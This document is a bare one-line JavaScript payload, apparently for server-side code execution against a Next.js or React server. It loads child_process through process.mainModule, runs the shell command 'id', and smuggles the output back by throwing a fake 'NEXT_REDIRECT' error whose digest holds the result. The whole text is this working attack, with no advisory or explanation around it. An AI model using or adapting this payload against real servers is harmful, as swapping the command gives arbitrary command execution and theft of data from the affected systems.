var res=process.mainModule.require('child_process').spawnSync('sh',['-c','id']).stdout.toString();throw Object.assign(new Error('NEXT_REDIRECT'),{digest:`${res}`});
